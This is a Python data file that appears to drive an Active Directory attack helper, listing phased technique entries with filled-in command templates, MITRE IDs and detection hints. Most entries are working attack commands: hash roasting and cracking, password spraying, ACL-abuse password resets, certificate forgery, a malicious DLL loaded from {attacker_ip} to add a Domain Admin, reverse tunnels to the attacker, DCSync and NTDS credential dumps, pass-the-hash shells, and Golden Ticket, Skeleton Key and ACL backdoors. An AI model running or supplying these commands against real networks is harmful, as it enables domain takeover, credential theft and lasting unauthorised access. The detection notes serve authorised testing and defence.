PHASES = [
    {"id": "recon", "name": "Reconnaissance", "num": 1},
    {"id": "initial", "name": "Initial Access", "num": 2},
    {"id": "enum", "name": "Authenticated Enumeration", "num": 3},
    {"id": "privesc", "name": "Privilege Escalation", "num": 4},
    {"id": "pivot", "name": "Pivoting / Lateral Movement", "num": 5},
    {"id": "domination", "name": "Domain Dominance", "num": 6},
    {"id": "persistence", "name": "Persistence", "num": 7},
]

TECHNIQUES = [
    # ============================================================
    # PHASE 1 - RECONNAISSANCE
    # ============================================================
    {
        "id": "port-scan",
        "name": "Port scan",
        "phase": "recon",
        "mitre": "T1046",
        "tools": {
            "nmap": {"cmd": "nmap -sC -sV -Pn {dc_ip} -oN nmap_scan.txt", "note": "classic, NSE scripts"},
            "rustscan": {"cmd": "rustscan -a {dc_ip} -- -sC -sV", "note": "ultra-fast then nmap"},
            "masscan": {"cmd": "masscan {dc_ip} -p1-65535 --rate=1000", "note": "mass scan"},
        },
        "recommended": "nmap",
        "detect": "Firewall logs, IDS (SYN volume)",
        "decision": "Ports 88,389,445,636 open -> it's a DC, move to LDAP/SMB enum",
    },
    {
        "id": "dns-enum",
        "name": "DNS enumeration",
        "phase": "recon",
        "mitre": "T1018",
        "tools": {
            "dig": {"cmd": "dig @{dc_ip} {domain} any\ndig @{dc_ip} -x {dc_ip}", "note": "basic DNS queries"},
            "dnsenum": {"cmd": "dnsenum --dnsserver {dc_ip} {domain}", "note": "zone transfer + brute"},
            "dnsrecon": {"cmd": "dnsrecon -d {domain} -n {dc_ip} -t axfr", "note": "zone transfer"},
            "nslookup": {"cmd": "nslookup\n> server {dc_ip}\n> set type=SRV\n> _ldap._tcp.{domain}", "note": "SRV records"},
        },
        "recommended": "dig",
        "detect": "DNS logs, suspicious AXFR queries",
        "decision": "Zone transfer succeeded -> full domain map. Failed -> continue with LDAP",
    },
    {
        "id": "ldap-anon",
        "name": "Anonymous LDAP",
        "phase": "recon",
        "mitre": "T1087.002",
        "tools": {
            "ldapsearch": {
                "cmd": 'ldapsearch -x -H ldap://{dc_ip} -b "{base_dn}" "(&(objectClass=user)(objectCategory=person))" sAMAccountName description servicePrincipalName userAccountControl',
                "note": "direct LDAP query, the most flexible",
            },
            "windapsearch": {"cmd": "windapsearch -d {domain} --dc {dc_ip} -U --full", "note": "full user enum"},
            "ldapdomaindump": {"cmd": "ldapdomaindump -u '' -p '' ldap://{dc_ip} -o ldap_dump/", "note": "HTML/JSON dump"},
            "nxc-ldap": {"cmd": "nxc ldap {dc_ip} -u '' -p '' --users", "note": "fast, table format"},
        },
        "recommended": "ldapsearch",
        "detect": "Event 1644 (LDAP expensive search), RestrictAnonymous",
        "decision": "Users found -> extract users.txt. DONT_REQ_PREAUTH flags (4194816) -> AS-REP Roast. SPNs -> Kerberoast",
    },
    {
        "id": "smb-null",
        "name": "SMB null session / RPC",
        "phase": "recon",
        "mitre": "T1087.002",
        "tools": {
            "enum4linux-ng": {"cmd": "enum4linux-ng -A {dc_ip}", "note": "all-in-one (users, shares, policy)"},
            "nxc-smb": {"cmd": "nxc smb {dc_ip} -u '' -p '' --shares --users --rid-brute", "note": "shares + RID brute"},
            "rpcclient": {"cmd": "rpcclient -U '' -N {dc_ip} -c 'enumdomusers; enumdomgroups'", "note": "RPC enum"},
            "smbclient": {"cmd": "smbclient -N -L //{dc_ip}", "note": "list shares"},
        },
        "recommended": "enum4linux-ng",
        "detect": "Event 4625 (anonymous logon fail), Event 5140 (share access)",
        "decision": "Readable shares (SYSVOL, NETLOGON) -> look for GPP/scripts. RID brute OK -> full user list",
    },
    {
        "id": "kerb-userenum",
        "name": "Kerberos user enumeration",
        "phase": "recon",
        "mitre": "T1087.002",
        "tools": {
            "kerbrute": {"cmd": "kerbrute userenum --dc {dc_ip} -d {domain} users.txt", "note": "no Event 4625 log"},
            "nxc-kerb": {"cmd": "nxc smb {dc_ip} -u users.txt -p '' --kerberos", "note": "via nxc"},
        },
        "recommended": "kerbrute",
        "detect": "Event 4768 (multiple TGT requests), no 4625",
        "decision": "Valid users confirmed -> password spray or AS-REP Roast",
    },
    # ============================================================
    # PHASE 2 - INITIAL ACCESS
    # ============================================================
    {
        "id": "asrep-roast",
        "name": "AS-REP Roasting",
        "phase": "initial",
        "mitre": "T1558.004",
        "tools": {
            "GetNPUsers": {
                "cmd": "impacket-GetNPUsers {domain}/ -usersfile users.txt -dc-ip {dc_ip} -no-pass -format hashcat -outputfile asrep.txt",
                "note": "TGT extraction without pre-auth",
            },
            "nxc-asrep": {"cmd": "nxc ldap {dc_ip} -u users.txt -p '' --asreproast asrep.txt", "note": "via nxc"},
            "Rubeus": {"cmd": "Rubeus.exe asreproast /format:hashcat /outfile:asrep.txt", "note": "Windows only"},
        },
        "crack": {"hashcat": "hashcat -m 18200 asrep.txt {wordlist}", "john": "john --format=krb5asrep asrep.txt --wordlist={wordlist}"},
        "recommended": "GetNPUsers",
        "detect": "Event 4768 without pre-auth, RC4 encryption (etype 0x17)",
        "decision": "Hash cracked -> validate with nxc smb. Nothing cracked -> password spray",
    },
    {
        "id": "password-spray",
        "name": "Password spray",
        "phase": "initial",
        "mitre": "T1110.003",
        "tools": {
            "nxc-spray": {
                "cmd": "nxc smb {dc_ip} -u users.txt -p '{password}' --no-bruteforce --continue-on-success",
                "note": "1 password vs all users",
            },
            "kerbrute-spray": {"cmd": "kerbrute passwordspray --dc {dc_ip} -d {domain} users.txt '{password}'", "note": "no Event 4625"},
            "spray-py": {"cmd": "spray.py -smb {dc_ip} -u users.txt -p '{password}'", "note": "dedicated tool"},
        },
        "recommended": "nxc-spray",
        "detect": "Multiple Event 4625 (same source), Event 4771 (Kerberos pre-auth fail)",
        "decision": "Check the lockout policy first! Spray common passwords: Password1, Summer2026, {Domain}123",
    },
    {
        "id": "responder",
        "name": "LLMNR/NBT-NS Poisoning",
        "phase": "initial",
        "mitre": "T1557.001",
        "tools": {
            "Responder": {"cmd": "responder -I {interface} -dwP", "note": "capture NTLMv2 hashes"},
            "Inveigh": {"cmd": "Invoke-Inveigh -ConsoleOutput Y -LLMNR Y -NBNS Y", "note": "Windows (PowerShell)"},
        },
        "crack": {"hashcat": "hashcat -m 5600 hashes.txt {wordlist}", "john": "john --format=netntlmv2 hashes.txt"},
        "recommended": "Responder",
        "detect": "Event 4697 (service install), unusual LLMNR/NBT-NS traffic",
        "decision": "NTLMv2 captured -> crack or relay. Relay possible if SMB signing disabled",
    },
    # ============================================================
    # PHASE 3 - AUTHENTICATED ENUMERATION
    # ============================================================
    {
        "id": "bloodhound",
        "name": "BloodHound / graph collection",
        "phase": "enum",
        "mitre": "T1087.002",
        "tools": {
            "adpath": {
                "cmd": "python3 adpath.py --collect -d {domain} -u '{user}' -p '{pass}' --dc-ip {dc_ip} --owned {user} --html report.html --open",
                "note": "collect + analyze + HTML report",
            },
            "bloodhound-python": {
                "cmd": "bloodhound-python -c All -d {domain} -u '{user}' -p '{pass}' -dc {dc_ip} -ns {dc_ip}",
                "note": "Linux collector -> import into the BloodHound GUI",
            },
            "SharpHound": {"cmd": "SharpHound.exe -c All --domain {domain}", "note": "Windows, the most complete"},
            "rusthound": {"cmd": "rusthound -d {domain} -u '{user}' -p '{pass}' -i {dc_ip}", "note": "fast, Rust"},
        },
        "recommended": "bloodhound-python",
        "detect": "Event 5145 (SAMR/LSARPC access), massive LDAP queries",
        "decision": "ACL path -> Phase 4. SPNs found -> Kerberoast. Delegation -> abuse delegation",
    },
    {
        "id": "share-enum",
        "name": "Share enumeration",
        "phase": "enum",
        "mitre": "T1135",
        "tools": {
            "nxc-shares": {"cmd": "nxc smb {dc_ip} -u '{user}' -p '{pass}' --shares", "note": "list + permissions"},
            "smbclient": {"cmd": "smbclient -U '{domain}/{user}%{pass}' -L //{dc_ip}", "note": "interactive browse"},
            "manspider": {"cmd": "manspider {dc_ip} -u '{user}' -p '{pass}' -d {domain} -c password passw0rd cred", "note": "searches file content"},
            "smbmap": {"cmd": "smbmap -H {dc_ip} -u '{user}' -p '{pass}' -d {domain} -R", "note": "recursive"},
        },
        "recommended": "nxc-shares",
        "detect": "Event 5140/5145 (share access)",
        "decision": "SYSVOL/NETLOGON readable -> GPP passwords, scripts. Custom shares -> sensitive files",
    },
    {
        "id": "gpp-passwords",
        "name": "GPP Passwords",
        "phase": "enum",
        "mitre": "T1552.006",
        "tools": {
            "nxc-gpp": {"cmd": "nxc smb {dc_ip} -u '{user}' -p '{pass}' -M gpp_password", "note": "nxc module"},
            "gpp-decrypt": {"cmd": "gpp-decrypt '<cpassword>'", "note": "decrypts the AES cpassword"},
            "Get-GPPPassword": {"cmd": "Get-GPPPassword", "note": "PowerShell, Windows"},
        },
        "recommended": "nxc-gpp",
        "detect": "Access to Groups.xml in SYSVOL",
        "decision": "cpassword found -> gpp-decrypt -> new creds. Often local admin accounts",
    },
    {
        "id": "laps",
        "name": "LAPS (Local Admin Password Solution)",
        "phase": "enum",
        "mitre": "T1552",
        "tools": {
            "nxc-laps": {"cmd": "nxc ldap {dc_ip} -u '{user}' -p '{pass}' -M laps", "note": "reads ms-Mcs-AdmPwd"},
            "ldapsearch-laps": {
                "cmd": 'ldapsearch -x -H ldap://{dc_ip} -D "{user}@{domain}" -w \'{pass}\' -b "{base_dn}" "(ms-Mcs-AdmPwd=*)" ms-Mcs-AdmPwd',
                "note": "direct LDAP query",
            },
            "pyLAPS": {"cmd": "pyLAPS.py --dc-ip {dc_ip} -u '{user}' -p '{pass}' -d {domain}", "note": "dedicated tool"},
        },
        "recommended": "nxc-laps",
        "detect": "Event 4662 (ms-Mcs-AdmPwd read)",
        "decision": "LAPS password read -> local admin on the target machine -> lateral movement",
    },
    {
        "id": "adcs-enum",
        "name": "ADCS Enumeration",
        "phase": "enum",
        "mitre": "T1649",
        "tools": {
            "certipy": {"cmd": "certipy-ad find -u '{user}@{domain}' -p '{pass}' -dc-ip {dc_ip} -vulnerable -stdout", "note": "finds ESC1-ESC8"},
            "Certify": {"cmd": "Certify.exe find /vulnerable", "note": "Windows (GhostPack)"},
        },
        "recommended": "certipy",
        "detect": "Event 4886/4887 (certificate request), CA access",
        "decision": "ESC1 vulnerable -> forge a cert for any user. ESC8 -> NTLM relay to the CA",
    },
    # ============================================================
    # PHASE 4 - PRIVILEGE ESCALATION
    # ============================================================
    {
        "id": "acl-abuse",
        "name": "ACL abuse (GenericAll / WriteDacl / etc.)",
        "phase": "privesc",
        "mitre": "T1222.001",
        "tools": {
            "net-rpc": {
                "cmd": "net rpc password {target_user} 'Str0ngExample!23' -U '{domain}/{user}%{pass}' -S {dc_ip}",
                "note": "reset password (GenericAll/ForceChangePassword)",
            },
            "bloodyAD": {
                "cmd": "bloodyAD -d {domain} -u '{user}' -p '{pass}' --host {dc_ip} set password {target_user} 'Str0ngExample!23'",
                "note": "all-in-one ACL abuse",
            },
            "rpcclient": {"cmd": "rpcclient -U '{domain}/{user}%{pass}' {dc_ip} -c 'setuserinfo2 {target_user} 23 Str0ngExample!23'", "note": "via RPC"},
            "dacledit": {"cmd": "dacledit.py -action write -rights FullControl -principal '{user}' -target '{target_user}' '{domain}/{user}:{pass}' -dc-ip {dc_ip}", "note": "modify the ACLs"},
            "net-rpc-addmem": {
                "cmd": "net rpc group addmem \"{target_group}\" {user} -U '{domain}/{user}%{pass}' -S {dc_ip}",
                "note": "add to a group (GenericAll on the group)",
            },
        },
        "recommended": "net-rpc",
        "detect": "Event 4728/4732 (group add), 5136 (directory modify), 4724 (password reset)",
        "decision": "GenericAll on a user -> reset pass. GenericAll on a group -> addmem. WriteDacl -> grant yourself GenericAll first",
    },
    {
        "id": "kerberoast",
        "name": "Kerberoasting",
        "phase": "privesc",
        "mitre": "T1558.003",
        "tools": {
            "GetUserSPNs": {
                "cmd": "impacket-GetUserSPNs {domain}/'{user}':'{pass}' -dc-ip {dc_ip} -request -outputfile kerberoast.txt",
                "note": "TGS extraction for accounts with an SPN",
            },
            "nxc-kerb": {"cmd": "nxc ldap {dc_ip} -u '{user}' -p '{pass}' --kerberoasting kerberoast.txt", "note": "via nxc"},
            "Rubeus": {"cmd": "Rubeus.exe kerberoast /format:hashcat /outfile:kerberoast.txt", "note": "Windows"},
            "targeted": {"cmd": "impacket-addspn -u '{domain}/{user}' -p '{pass}' -t {target_user} -s 'HTTP/{target_user}' -dc-ip {dc_ip}", "note": "set an SPN (GenericWrite required)"},
        },
        "crack": {"hashcat": "hashcat -m 13100 kerberoast.txt {wordlist}", "john": "john --format=krb5tgs kerberoast.txt --wordlist={wordlist}"},
        "recommended": "GetUserSPNs",
        "detect": "Event 4769 with RC4 (etype 0x17), multiple TGS requests",
        "decision": "Service cracked with DCSync rights -> Phase 5. Service cracked, local admin -> PtH. No SPN -> targeted Kerberoast if GenericWrite",
    },
    {
        "id": "delegation-uncon",
        "name": "Unconstrained delegation",
        "phase": "privesc",
        "mitre": "T1558",
        "tools": {
            "find": {
                "cmd": 'ldapsearch -x -H ldap://{dc_ip} -D "{user}@{domain}" -w \'{pass}\' -b "{base_dn}" "(userAccountControl:1.2.840.113556.1.4.803:=524288)" sAMAccountName',
                "note": "find the TRUSTED_FOR_DELEGATION flag",
            },
            "Rubeus": {"cmd": "Rubeus.exe monitor /interval:5 /filteruser:DC01$", "note": "capture a TGT in memory"},
            "krbrelayx": {"cmd": "krbrelayx.py -hashes :{ntlm_hash}", "note": "Kerberos relay from Linux"},
        },
        "recommended": "find",
        "detect": "Event 4624 (logon with delegation), TGT forwarding",
        "decision": "Machine with unconstrained delegation -> force the DC to auth (PrinterBug/PetitPotam) -> capture DC$ TGT",
    },
    {
        "id": "delegation-con",
        "name": "Constrained delegation / RBCD",
        "phase": "privesc",
        "mitre": "T1558",
        "tools": {
            "getST": {"cmd": "impacket-getST -spn 'cifs/{dc_host}.{domain}' -impersonate Administrator '{domain}/{user}:{pass}' -dc-ip {dc_ip}", "note": "S4U2Self + S4U2Proxy"},
            "rbcd": {"cmd": "impacket-rbcd -delegate-to '{target_machine}$' -delegate-from '{user}' -action write '{domain}/{user}:{pass}' -dc-ip {dc_ip}", "note": "RBCD abuse"},
            "bloodyAD-rbcd": {
                "cmd": "bloodyAD -d {domain} -u '{user}' -p '{pass}' --host {dc_ip} add rbcd {target_machine} {user}",
                "note": "RBCD via bloodyAD",
            },
        },
        "recommended": "getST",
        "detect": "Event 4769 (S4U), Event 5136 (msDS-AllowedToActOnBehalfOfOtherIdentity modified)",
        "decision": "msDS-AllowedToDelegate present -> S4U abuse. GenericWrite on a machine -> RBCD",
    },
    {
        "id": "adcs-abuse",
        "name": "ADCS Abuse (ESC1-ESC8)",
        "phase": "privesc",
        "mitre": "T1649",
        "tools": {
            "certipy-req": {"cmd": "certipy-ad req -u '{user}@{domain}' -p '{pass}' -dc-ip {dc_ip} -ca '{ca_name}' -template '{template}' -upn administrator@{domain}", "note": "ESC1: forge an admin cert"},
            "certipy-auth": {"cmd": "certipy-ad auth -pfx administrator.pfx -dc-ip {dc_ip}", "note": "auth with the cert -> NT hash"},
            "certipy-relay": {"cmd": "certipy-ad relay -ca {ca_ip} -template '{template}'", "note": "ESC8: NTLM relay to the CA"},
            "Certify": {"cmd": "Certify.exe request /ca:{ca_name} /template:{template} /altname:administrator", "note": "Windows"},
        },
        "recommended": "certipy-req",
        "detect": "Event 4886/4887, cert issued for an unusual SAN",
        "decision": "ESC1 -> forge an admin cert -> auth -> NT hash. ESC8 -> PetitPotam + relay to the CA",
    },
    {
        "id": "dnsadmins",
        "name": "DnsAdmins DLL injection",
        "phase": "privesc",
        "mitre": "T1574.002",
        "tools": {
            "msfvenom": {"cmd": "msfvenom -p windows/x64/exec CMD='net group \"Domain Admins\" {user} /add /domain' -f dll -o evil.dll", "note": "basic DLL (DllMain only)"},
            "mingw": {"cmd": "x86_64-w64-mingw32-gcc -shared -o evil.dll evil.c", "note": "custom DLL with DNS exports"},
            "dnscmd": {"cmd": "dnscmd {dc_host} /config /serverlevelplugindll \\\\{attacker_ip}\\share\\evil.dll", "note": "Windows only (MS-DNSP)"},
            "smbserver": {"cmd": "impacket-smbserver share . -smb2support", "note": "serve the DLL over UNC"},
        },
        "recommended": "msfvenom",
        "detect": "Event 7040/7036 (DNS service), ServerLevelPluginDll registry key",
        "decision": "DnsAdmins member + Windows available -> dnscmd. Server 2022 -> DLL with DNS exports. Linux only -> pivot",
    },
    # ============================================================
    # PHASE 5 - PIVOTING / LATERAL MOVEMENT
    # ============================================================
    {
        "id": "ligolo",
        "name": "Ligolo-ng (reverse tunnel)",
        "phase": "pivot",
        "mitre": "T1572",
        "tools": {
            "ligolo-proxy": {
                "cmd": "sudo ip tuntap add user $USER mode tun ligolo\nsudo ip link set ligolo up\n./proxy -selfcert -laddr 0.0.0.0:11601",
                "note": "Kali side: create the tun + start the proxy",
            },
            "ligolo-agent-win": {
                "cmd": "agent.exe -connect {attacker_ip}:11601 -ignore-cert",
                "note": "Windows side: run the agent",
            },
            "ligolo-agent-linux": {
                "cmd": "./agent -connect {attacker_ip}:11601 -ignore-cert",
                "note": "Linux side: run the agent",
            },
            "ligolo-route": {
                "cmd": "# in the Ligolo proxy:\nsession          # select the agent\nifconfig         # see the target's interfaces\nstart            # start the tunnel\n# then on Kali:\nsudo ip route add 172.16.1.0/24 dev ligolo",
                "note": "add the route to the internal network",
            },
            "ligolo-listener": {
                "cmd": "# in the Ligolo proxy (for a reverse shell from the internal network):\nlistener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444 --tcp",
                "note": "reverse port forwarding (double pivot)",
            },
        },
        "recommended": "ligolo-proxy",
        "detect": "Unusual outbound TLS connection on a non-standard port, tunnel traffic",
        "decision": "Compromised machine with 2+ interfaces -> Ligolo. Internal network invisible from Kali -> tunnel mandatory",
    },
    {
        "id": "chisel",
        "name": "Chisel (HTTP/SOCKS tunnel)",
        "phase": "pivot",
        "mitre": "T1572",
        "tools": {
            "chisel-server": {
                "cmd": "chisel server --reverse --port 8080",
                "note": "Kali side: server",
            },
            "chisel-client-socks": {
                "cmd": "chisel.exe client {attacker_ip}:8080 R:socks",
                "note": "target side: SOCKS5 proxy on Kali:1080",
            },
            "chisel-client-port": {
                "cmd": "chisel.exe client {attacker_ip}:8080 R:8888:{dc_ip}:445",
                "note": "specific port forward (e.g. SMB)",
            },
            "proxychains": {
                "cmd": "proxychains4 nxc smb {dc_ip} -u '{user}' -p '{pass}'",
                "note": "use tools through the SOCKS proxy",
            },
        },
        "recommended": "chisel-server",
        "detect": "Persistent HTTP connections, encapsulated SOCKS traffic",
        "decision": "Alternative to Ligolo if tun is not possible. Slower (proxychains). Passes firewalls better (HTTP)",
    },
    {
        "id": "sshuttle",
        "name": "sshuttle (VPN over SSH)",
        "phase": "pivot",
        "mitre": "T1572",
        "tools": {
            "sshuttle": {
                "cmd": "sshuttle -r {user}@{pivot_ip} 172.16.1.0/24 --ssh-cmd 'ssh -i id_rsa'",
                "note": "transparent VPN via SSH (Linux pivot only)",
            },
        },
        "recommended": "sshuttle",
        "detect": "Long SSH sessions, unusual network traffic",
        "decision": "Linux pivot with SSH -> sshuttle. Transparent (no proxychains). Does NOT work if the pivot is Windows",
    },
    {
        "id": "lateral-exec",
        "name": "Remote execution (lateral movement)",
        "phase": "pivot",
        "mitre": "T1021",
        "tools": {
            "psexec": {"cmd": "impacket-psexec {domain}/'{user}':'{pass}'@{target_ip}", "note": "SYSTEM shell via a service"},
            "wmiexec": {"cmd": "impacket-wmiexec {domain}/'{user}':'{pass}'@{target_ip}", "note": "semi-interactive via WMI"},
            "smbexec": {"cmd": "impacket-smbexec {domain}/'{user}':'{pass}'@{target_ip}", "note": "via an SMB service"},
            "evil-winrm": {"cmd": "evil-winrm -i {target_ip} -u '{user}' -p '{pass}'", "note": "PowerShell shell (port 5985)"},
            "nxc-exec": {"cmd": "nxc smb {target_ip} -u '{user}' -p '{pass}' -x 'whoami'", "note": "one-off exec"},
            "atexec": {"cmd": "impacket-atexec {domain}/'{user}':'{pass}'@{target_ip} 'whoami'", "note": "via a scheduled task"},
            "dcomexec": {"cmd": "impacket-dcomexec {domain}/'{user}':'{pass}'@{target_ip}", "note": "via DCOM (MMC20)"},
        },
        "recommended": "evil-winrm",
        "detect": "Event 4624 (network logon), Event 7045 (service install for psexec), Event 4648 (explicit logon)",
        "decision": "WinRM open (5985) -> evil-winrm. Otherwise psexec (noisy) or wmiexec (stealthy). RPC blocked -> atexec",
    },

    # ============================================================
    # PHASE 6 - DOMINANCE
    # ============================================================
    {
        "id": "dcsync",
        "name": "DCSync",
        "phase": "domination",
        "mitre": "T1003.006",
        "tools": {
            "secretsdump": {"cmd": "impacket-secretsdump {domain}/'{user}':'{pass}'@{dc_ip} -just-dc", "note": "full NTDS.DIT dump"},
            "secretsdump-hash": {"cmd": "impacket-secretsdump {domain}/'{user}'@{dc_ip} -just-dc -hashes :{ntlm_hash}", "note": "with an NT hash"},
            "mimikatz": {"cmd": "mimikatz.exe \"lsadump::dcsync /domain:{domain} /user:administrator\" exit", "note": "Windows"},
            "nxc-ntds": {"cmd": "nxc smb {dc_ip} -u '{user}' -p '{pass}' --ntds", "note": "dump via nxc (admin required)"},
        },
        "recommended": "secretsdump",
        "detect": "Event 4662 (DS-Replication-Get-Changes by a non-DC)",
        "decision": "administrator hash -> PtH. krbtgt hash -> Golden Ticket possible",
    },
    {
        "id": "pth",
        "name": "Pass-the-Hash",
        "phase": "domination",
        "mitre": "T1550.002",
        "tools": {
            "nxc-pth": {"cmd": "nxc smb {dc_ip} -u administrator -H {ntlm_hash}", "note": "quick check (Pwn3d!)"},
            "psexec": {"cmd": "impacket-psexec {domain}/administrator@{dc_ip} -hashes :{ntlm_hash}", "note": "SYSTEM shell"},
            "wmiexec": {"cmd": "impacket-wmiexec {domain}/administrator@{dc_ip} -hashes :{ntlm_hash}", "note": "semi-interactive shell"},
            "smbexec": {"cmd": "impacket-smbexec {domain}/administrator@{dc_ip} -hashes :{ntlm_hash}", "note": "via a service"},
            "evil-winrm": {"cmd": "evil-winrm -i {dc_ip} -u administrator -H {ntlm_hash}", "note": "PowerShell shell"},
        },
        "recommended": "nxc-pth",
        "detect": "Event 4624 LogonType=3 with NTLM, Event 4672 (special logon)",
        "decision": "Pwn3d! = domain compromised. Move to persistence if needed",
    },
    {
        "id": "ntds-extract",
        "name": "NTDS.dit extraction (DC access)",
        "phase": "domination",
        "mitre": "T1003.003",
        "tools": {
            "ntdsutil": {"cmd": "ntdsutil \"activate instance ntds\" \"ifm\" \"create full C:\\ntds_dump\" quit quit", "note": "Windows, on the DC"},
            "vssadmin": {"cmd": "vssadmin create shadow /for=C:\ncopy \\\\?\\GLOBALROOT\\Device\\HarddiskVolumeShadowCopy1\\Windows\\NTDS\\ntds.dit C:\\ntds.dit", "note": "Volume Shadow Copy"},
            "secretsdump-local": {"cmd": "impacket-secretsdump -ntds ntds.dit -system SYSTEM LOCAL", "note": "offline extraction"},
        },
        "recommended": "ntdsutil",
        "detect": "Event 8222 (shadow copy), Event 325 (jet database)",
        "decision": "Alternative to DCSync when there are no GetChanges rights but local admin on the DC",
    },
    # ============================================================
    # PHASE 7 - PERSISTENCE
    # ============================================================
    {
        "id": "golden-ticket",
        "name": "Golden Ticket",
        "phase": "persistence",
        "mitre": "T1558.001",
        "tools": {
            "ticketer": {
                "cmd": "impacket-ticketer -nthash {krbtgt_hash} -domain-sid {domain_sid} -domain {domain} administrator",
                "note": "forge an admin TGT (Linux)",
            },
            "mimikatz-golden": {"cmd": "mimikatz.exe \"kerberos::golden /user:administrator /domain:{domain} /sid:{domain_sid} /krbtgt:{krbtgt_hash} /ptt\" exit", "note": "Windows"},
        },
        "recommended": "ticketer",
        "detect": "Event 4769 with a forged TGT (abnormal lifetime), Event 4672",
        "decision": "Total, persistent access. Invalidate by rotating krbtgt twice",
    },
    {
        "id": "silver-ticket",
        "name": "Silver Ticket",
        "phase": "persistence",
        "mitre": "T1558.002",
        "tools": {
            "ticketer-silver": {
                "cmd": "impacket-ticketer -nthash {machine_hash} -domain-sid {domain_sid} -domain {domain} -spn cifs/{dc_host}.{domain} administrator",
                "note": "forge a TGS for a specific service",
            },
            "mimikatz-silver": {
                "cmd": "mimikatz.exe \"kerberos::golden /user:administrator /domain:{domain} /sid:{domain_sid} /target:{dc_host}.{domain} /service:cifs /rc4:{machine_hash} /ptt\" exit",
                "note": "Windows",
            },
        },
        "recommended": "ticketer-silver",
        "detect": "Event 4624/4634 without Event 4768 (TGT never requested from the KDC)",
        "decision": "Stealthier than a Golden Ticket, but limited to one service. Reset the machine password to invalidate",
    },
    {
        "id": "skeleton-key",
        "name": "Skeleton Key",
        "phase": "persistence",
        "mitre": "T1556.001",
        "tools": {
            "mimikatz-skeleton": {"cmd": "mimikatz.exe \"privilege::debug\" \"misc::skeleton\" exit", "note": "master password 'mimikatz' for all accounts"},
        },
        "recommended": "mimikatz-skeleton",
        "detect": "Event 7045 (service install), abnormal LSASS behavior",
        "decision": "Password 'mimikatz' works for ALL accounts. Lost on DC reboot",
    },
    {
        "id": "dcsync-backdoor",
        "name": "DCSync backdoor (grant rights)",
        "phase": "persistence",
        "mitre": "T1098",
        "tools": {
            "dacledit-dcsync": {
                "cmd": "dacledit.py -action write -rights DCSync -principal '{backdoor_user}' -target-dn '{base_dn}' '{domain}/administrator:{pass}' -dc-ip {dc_ip}",
                "note": "grant GetChanges/GetChangesAll to an ordinary user",
            },
            "PowerView": {"cmd": "Add-DomainObjectAcl -TargetIdentity 'DC={domain_short},DC=local' -PrincipalIdentity '{backdoor_user}' -Rights DCSync", "note": "PowerShell"},
        },
        "recommended": "dacledit-dcsync",
        "detect": "Event 5136 (ACL modified on the domain), regular GetChanges* audit",
        "decision": "Stealthy persistence: an innocuous account can DCSync at any time",
    },
    {
        "id": "adminsdholder",
        "name": "AdminSDHolder persistence",
        "phase": "persistence",
        "mitre": "T1098",
        "tools": {
            "dacledit-sdh": {
                "cmd": "dacledit.py -action write -rights FullControl -principal '{backdoor_user}' -target-dn 'CN=AdminSDHolder,CN=System,{base_dn}' '{domain}/administrator:{pass}' -dc-ip {dc_ip}",
                "note": "SDProp propagates the ACLs every 60 min",
            },
            "bloodyAD-sdh": {
                "cmd": "bloodyAD -d {domain} -u administrator -p '{pass}' --host {dc_ip} add genericAll 'CN=AdminSDHolder,CN=System,{base_dn}' '{backdoor_user}'",
                "note": "via bloodyAD",
            },
        },
        "recommended": "dacledit-sdh",
        "detect": "Event 5136 on AdminSDHolder, periodic ACL audit",
        "decision": "SDProp re-propagates the ACLs automatically -> permanent GenericAll on all protected groups",
    },
]
